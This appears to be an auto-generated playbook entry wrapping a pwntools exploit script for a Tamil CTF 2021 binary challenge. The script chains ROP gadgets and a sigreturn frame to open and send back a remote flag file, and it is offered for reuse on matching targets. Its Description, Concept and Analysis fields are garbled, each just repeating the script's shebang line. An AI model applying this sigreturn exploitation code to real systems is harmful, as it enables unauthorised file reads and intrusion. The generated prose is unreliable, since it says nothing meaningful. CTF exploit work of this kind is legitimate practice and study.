# working.exploit

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-11E3EF214B63A35D`
> Repository: nobodyisnobody/write-ups
> Original path: Tamil.CTF.2021/pwn/Insecure.System/working.exploit.py
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/Tamil.CTF.2021/pwn/Insecure.System/working.exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Tamil.CTF.2021
**Difficulty:** 

## Description

!/usr/bin/env python -*- coding: utf-8 -*-

## Concept

!/usr/bin/env python -*- coding: utf-8 -*-

## Objective

Use the documented working.exploit script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- working.exploit
- binary_exploitation
- Python

## Tools

python, pwntools, file

## Phases

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*-

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'debug'

exe = ELF('./echo-echo')

host, port = "{target_ip}", "9002"

p = remote(host,port)

'''
0000000000400080 :
  400080:	68 9e 00 40 00       	push   0x40009e
  400085:	bf 00 00 00 00       	mov    edi,0x0
  40008a:	48 89 e6             	mov    rsi,rsp
  40008d:	48 83 ee 08          	sub    rsi,0x8
  400091:	ba 2c 01 00 00       	mov    edx,0x12c
  400096:	b8 00 00 00 00       	mov    eax,0x0
  40009b:	0f 05                	syscall 
  40009d:	c3                   	ret    

000000000040009e :
  40009e:	68 bc 00 40 00       	push   0x4000bc
  4000a3:	48 89 e6             	mov    rsi,rsp
  4000a6:	48 83 ee 08          	sub    rsi,0x8
  4000aa:	ba 08 00 00 00       	mov    edx,0x8
  4000af:	b8 01 00 00 00       	mov    eax,0x1
  4000b4:	bf 01 00 00 00       	mov    edi,0x1
  4000b9:	0f 05                	syscall 
  4000bb:	c3                   	ret    

00000000004000bc :
  4000bc:	b8 3c 00 00 00       	mov    eax,0x3c
  4000c1:	0f 05                	syscall 
'''

# sendfile sigrop frame ; send us back the opened file via stdout
frame = SigreturnFrame(arch="amd64", kernel="amd64")
frame.rax = 40		# sendfile syscall number
frame.rdi = 1		# stdout
frame.rsi = 5		# remote fd for file opened (found after some tries)
frame.rdx = 0
frame.r10 = 512		# arbitrary size
frame.rsp = 0x400800	# arbitrary stack address (will crash after output anyway)
frame.rip = 0x40009b    # syscall gadget

frame = bytes(frame)
frame = frame[0:0xd0]	# we cut down the size of the frame, because we don't care of the end (empty)

gadget1 = 0x4000a3

# first return back to read, but at sub rsi,8 to write before our buffer the filename
payload = p64(0xdeadbeef)+p64(0x40008d)
payload = payload.ljust(0x12c,'\x00')
p.send(payload)

# send the filename to open and continue ROPPING, sometimes output 8 bytes, to stop between read & write
payload2 = '/proc/self/cwd/flag.txt'.ljust(24,'\x00')+p64(0x40009b)+p64(0x4000a3)+p64(0x400085)
# set the length of this payload to 257, to set eax=257 for next part (openfileat syscall)
payload2 = payload2.ljust(257,b'\x00')
p.send(payload2)

print(p.recv(8))

# put the frame for the sigrop on stack
payload3 = p64(0xdeadbeef)+p64(0x400085)+p64(0xdeadbeef)+frame
payload3 = payload3.ljust(0x12c,'\x00')
p.send(payload3)

# set this payload length to 15, to set eax=15 for sigreturn syscall
payload4 = p64(0xdeadbeef)+p64(0x40009b)[0:7]
payload4 = payload4.ljust(15,b'\x00')
p.send(payload4)

# we receive back flag now send by the sendfile sigrop
p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `Tamil.CTF.2021/pwn/Insecure.System/working.exploit.py`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/Tamil.CTF.2021/pwn/Insecure.System/working.exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
